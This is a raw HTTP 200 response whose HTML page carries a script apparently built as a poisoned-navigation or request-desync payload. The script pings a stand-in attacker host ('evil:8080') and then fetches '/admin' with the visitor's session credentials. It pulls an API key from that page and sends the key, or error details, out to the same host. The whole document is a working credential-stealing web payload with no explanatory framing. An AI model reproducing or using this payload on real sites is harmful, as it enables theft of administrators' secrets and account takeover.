HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
Content-Length: 486
Cache-Control: no-store

<!doctype html><meta charset=utf-8><title>x</title><script>new Image().src='http://evil:8080/leak?DESYNC_NAV_FIRED='+Math.random();fetch('/admin',{credentials:'include'}).then(r=>r.text()).then(t=>{var m=t.match(/api-key">([0-9a-f]{16})/);new Image().src='http://evil:8080/leak?DESYNCKEY='+(m?m[1]:'nokey_len'+t.length+'_code'+(t.slice(0,20)));}).catch(e=>{new Image().src='http://evil:8080/leak?DESYNCERR='+encodeURIComponent(String(e).slice(0,50))});</script><body>poisoned-nav</body>